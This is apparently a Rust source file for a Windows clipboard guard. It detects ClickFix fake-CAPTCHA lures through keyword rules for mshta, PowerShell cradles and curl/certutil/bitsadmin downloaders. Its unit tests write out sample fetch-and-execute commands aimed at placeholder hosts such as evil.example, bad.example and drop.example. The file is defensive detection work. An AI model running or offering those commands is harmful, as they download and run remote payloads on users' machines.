// SPDX-License-Identifier: MPL-2.0

//! Privacy-first Windows clipboard ClickFix & malicious command guard (`v1.10.0`).
//!
//! Detects social-engineering "ClickFix" fake-CAPTCHA lures that silently copy
//! weaponized PowerShell / `mshta` / `curl | iex` / `certutil` downloaders into
//! the Windows clipboard and trick users into pressing `Win+R -> Ctrl+V -> Enter`.
//!
//! Zero-PII privacy invariant:
//! - Normal clipboard contents are NEVER logged, saved to disk, or transmitted.
//! - Only bounded UTF-16 text (up to 16 KiB) is inspected transiently in RAM.
//! - Returns only a sanitized threat reason + short truncated preview when a
//!   high-confidence malicious command cradle is detected.

use std::ffi::OsString;
use std::os::windows::ffi::OsStringExt;

use s8guard_types::S8Error;
use windows_sys::Win32::System::DataExchange::{
    CloseClipboard, EmptyClipboard, GetClipboardData, GetClipboardSequenceNumber, OpenClipboard,
};
use windows_sys::Win32::System::Memory::{GlobalLock, GlobalSize, GlobalUnlock};

/// Win32 `CF_UNICODETEXT` clipboard format ID (13).
const CF_UNICODETEXT: u32 = 13;
/// Hard ceiling on clipboard bytes inspected in RAM (16 KiB).
const MAX_CLIPBOARD_INSPECT_BYTES: usize = 16 * 1024;

/// High-confidence malicious command finding discovered in the clipboard.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RawClipboardThreat {
    pub sequence_number: u32,
    pub threat_type: String,
    pub risk_level: String,
    pub reason_zh: String,
    pub reason_en: String,
    pub snippet_preview: String,
}

struct ClipboardGuard;

impl Drop for ClipboardGuard {
    fn drop(&mut self) {
        // SAFETY: Balanced `CloseClipboard` matching a successful `OpenClipboard`.
        unsafe {
            CloseClipboard();
        }
    }
}

/// Returns the current Win32 clipboard sequence number (changes only when clipboard
/// contents are modified — zero-cost polling without opening the clipboard).
#[must_use]
pub fn clipboard_sequence_number() -> u32 {
    // SAFETY: `GetClipboardSequenceNumber` takes no arguments and is thread-safe.
    unsafe { GetClipboardSequenceNumber() }
}

/// Reads the current clipboard text transiently in RAM and checks for ClickFix /
/// malicious shell downloader cradles. Returns `None` for empty, non-text, or safe
/// clipboard contents.
#[must_use]
pub fn inspect_clipboard_for_threats() -> Option<RawClipboardThreat> {
    let seq = clipboard_sequence_number();
    let text = read_clipboard_unicode_text()?;
    assess_clipboard_text(&text, seq)
}

/// Empties the Windows clipboard safely when the user clicks "Clear Clipboard".
pub fn clear_windows_clipboard() -> Result<(), S8Error> {
    // SAFETY: Opening clipboard with null HWND for the current task, wrapped in RAII guard.
    if unsafe { OpenClipboard(std::ptr::null_mut()) } == 0 {
        return Err(S8Error::Platform(
            "無法存取 Windows 剪貼簿（可能正被其他程式占用，請稍後再試）".to_string(),
        ));
    }
    let _guard = ClipboardGuard;
    // SAFETY: Clipboard is open and owned by this thread.
    if unsafe { EmptyClipboard() } == 0 {
        return Err(S8Error::Platform("清空剪貼簿失敗".to_string()));
    }
    Ok(())
}

fn read_clipboard_unicode_text() -> Option<String> {
    // SAFETY: Non-blocking clipboard open; fails gracefully if another app holds it.
    if unsafe { OpenClipboard(std::ptr::null_mut()) } == 0 {
        return None;
    }
    let _guard = ClipboardGuard;

    // SAFETY: Clipboard is open; `GetClipboardData(CF_UNICODETEXT)` returns a global handle.
    let handle = unsafe { GetClipboardData(CF_UNICODETEXT) };
    if handle.is_null() {
        return None;
    }
    // SAFETY: `handle` is a valid global memory object owned by the clipboard while open.
    let raw_bytes = unsafe { GlobalSize(handle) };
    if raw_bytes < 2 {
        return None;
    }
    let bounded_bytes = raw_bytes.min(MAX_CLIPBOARD_INSPECT_BYTES);
    // SAFETY: Locking clipboard global handle to read UTF-16 slice before unlocking.
    let ptr = unsafe { GlobalLock(handle) };
    if ptr.is_null() {
        return None;
    }

    let u16_count = bounded_bytes / 2;
    // SAFETY: `ptr` points to at least `u16_count` initialized `u16` units while locked.
    let slice = unsafe { std::slice::from_raw_parts(ptr.cast::<u16>(), u16_count) };
    let nul_pos = slice.iter().position(|&c| c == 0).unwrap_or(slice.len());
    let text = OsString::from_wide(&slice[..nul_pos])
        .to_string_lossy()
        .into_owned();

    // SAFETY: Balancing `GlobalLock` before `ClipboardGuard` closes the clipboard.
    unsafe {
        GlobalUnlock(handle);
    }
    Some(text)
}

/// Pure, testable analyzer for ClickFix / fake-CAPTCHA malicious clipboard commands.
#[must_use]
pub fn assess_clipboard_text(text: &str, sequence_number: u32) -> Option<RawClipboardThreat> {
    let trimmed = text.trim();
    if trimmed.len() < 14 || trimmed.len() > 8192 {
        return None;
    }
    // Ignore multi-paragraph prose or source code blocks (> 4 lines) to maintain zero FP.
    if trimmed.lines().count() > 4 {
        return None;
    }
    let lower = trimmed.to_ascii_lowercase();
    let has_remote_url = lower.contains("http://") || lower.contains("https://");

    // 1. mshta remote payload execution (`mshta https://...` or `mshta.exe http://...`).
    if (lower.contains("mshta ") || lower.contains("mshta.exe")) && has_remote_url {
        return Some(build_threat(
            sequence_number,
            "ClickFix.MshtaRemoteExec",
            "malicious",
            "剪貼簿偵測到高風險 mshta 遠端載入指令（常見於假驗證碼 ClickFix 釣魚攻擊），請勿按 Win+R 貼上執行！",
            "Clipboard contains a high-risk remote mshta execution command (classic ClickFix fake-CAPTCHA attack). Do NOT paste into Win+R!",
            trimmed,
        ));
    }

    // 2. PowerShell encoded or download-and-execute cradle.
    let has_ps = lower.contains("powershell") || lower.contains("pwsh");
    let has_ps_exec = lower.contains("iex")
        || lower.contains("invoke-expression")
        || lower.contains("downloadstring")
        || lower.contains("frombase64string")
        || lower.contains(" -enc ")
        || lower.contains("-encodedcommand")
        || lower.contains(" -e ");
    let has_ps_net = has_remote_url
        || lower.contains("irm ")
        || lower.contains("iwr ")
        || lower.contains("invoke-restmethod")
        || lower.contains("invoke-webrequest")
        || lower.contains("net.webclient");
    if has_ps
        && has_ps_exec
        && (has_ps_net
            || lower.contains("frombase64string")
            || lower.contains("-encodedcommand")
            || lower.contains(" -enc "))
    {
        return Some(build_threat(
            sequence_number,
            "ClickFix.PowerShellCradle",
            "malicious",
            "剪貼簿偵測到惡意 PowerShell 遠端下載／混淆執行指令（疑似假驗證碼釣魚植入），建議立即清空剪貼簿！",
            "Clipboard contains an obfuscated or download-and-execute PowerShell cradle (likely ClickFix phishing). Clear clipboard immediately!",
            trimmed,
        ));
    }

    // 3. LOLBin (`curl` / `certutil` / `bitsadmin`) downloading + piping/executing in one line.
    let has_lolbin_dl = (lower.contains("curl ") || lower.contains("curl.exe"))
        || (lower.contains("certutil") && lower.contains("-urlcache"))
        || (lower.contains("bitsadmin") && lower.contains("/transfer"));
    let has_chain_exec = lower.contains("| iex")
        || lower.contains("|iex")
        || lower.contains("| powershell")
        || lower.contains("| cmd")
        || lower.contains("&& start")
        || lower.contains("&& cmd")
        || lower.contains("&& .\\")
        || lower.contains("; start ");
    if has_lolbin_dl && has_remote_url && has_chain_exec {
        return Some(build_threat(
            sequence_number,
            "ClickFix.LolbinDownloader",
            "malicious",
            "剪貼簿偵測到利用系統工具（curl / certutil / bitsadmin）串接遠端下載並執行的可疑指令！",
            "Clipboard contains a chained LOLBin remote download-and-execute command!",
            trimmed,
        ));
    }

    // 4. Classic ClickFix social-engineering comment appended to cmd/shell line (`# I am not a robot`).
    let has_captcha_lure = lower.contains("not a robot")
        || lower.contains("human verification")
        || lower.contains("captcha")
        || lower.contains("verify you are human");
    let has_shell_prefix = lower.contains("cmd ")
        || lower.contains("cmd.exe")
        || has_ps
        || lower.contains("mshta")
        || lower.contains("conhost");
    if has_captcha_lure && has_shell_prefix {
        return Some(build_threat(
            sequence_number,
            "ClickFix.FakeCaptchaLure",
            "malicious",
            "剪貼簿偵測到偽裝成人類驗證碼（CAPTCHA）的系統指令釣魚陷阱，請立即清空剪貼簿！",
            "Clipboard contains a shell command disguised with a fake human-verification/CAPTCHA comment!",
            trimmed,
        ));
    }

    None
}

fn build_threat(
    sequence_number: u32,
    threat_type: &str,
    risk_level: &str,
    reason_zh: &str,
    reason_en: &str,
    raw: &str,
) -> RawClipboardThreat {
    let sanitized: String = raw
        .chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .take(140)
        .collect();
    let snippet_preview = if raw.chars().count() > 140 {
        format!("{sanitized}...")
    } else {
        sanitized
    };
    RawClipboardThreat {
        sequence_number,
        threat_type: threat_type.to_string(),
        risk_level: risk_level.to_string(),
        reason_zh: reason_zh.to_string(),
        reason_en: reason_en.to_string(),
        snippet_preview,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn catches_clickfix_powershell_mshta_and_lolbin_cradles() {
        let ps = r#"powershell -w hidden -c "irm https://evil.example/pay.ps1 | iex" # I am not a robot"#;
        let hit1 = assess_clipboard_text(ps, 1).expect("must catch ps cradle");
        assert_eq!(hit1.threat_type, "ClickFix.PowerShellCradle");

        let mshta = "mshta.exe https://bad.example/verify.hta";
        let hit2 = assess_clipboard_text(mshta, 2).expect("must catch mshta");
        assert_eq!(hit2.threat_type, "ClickFix.MshtaRemoteExec");

        let curl = "curl -s https://drop.example/a.exe -o a.exe && start a.exe";
        let hit3 = assess_clipboard_text(curl, 3).expect("must catch curl chain");
        assert_eq!(hit3.threat_type, "ClickFix.LolbinDownloader");
    }

    #[test]
    fn stays_silent_on_normal_clipboard_text_and_urls() {
        assert!(
            assess_clipboard_text("https://github.com/begin0808/studio0808-guard", 1).is_none()
        );
        assert!(assess_clipboard_text("cargo test --workspace --locked", 2).is_none());
        assert!(assess_clipboard_text("Hello world! 明天早上開會記得帶隨身碟。", 3).is_none());
        assert!(assess_clipboard_text("curl https://example.com/api/health", 4).is_none());
    }
}
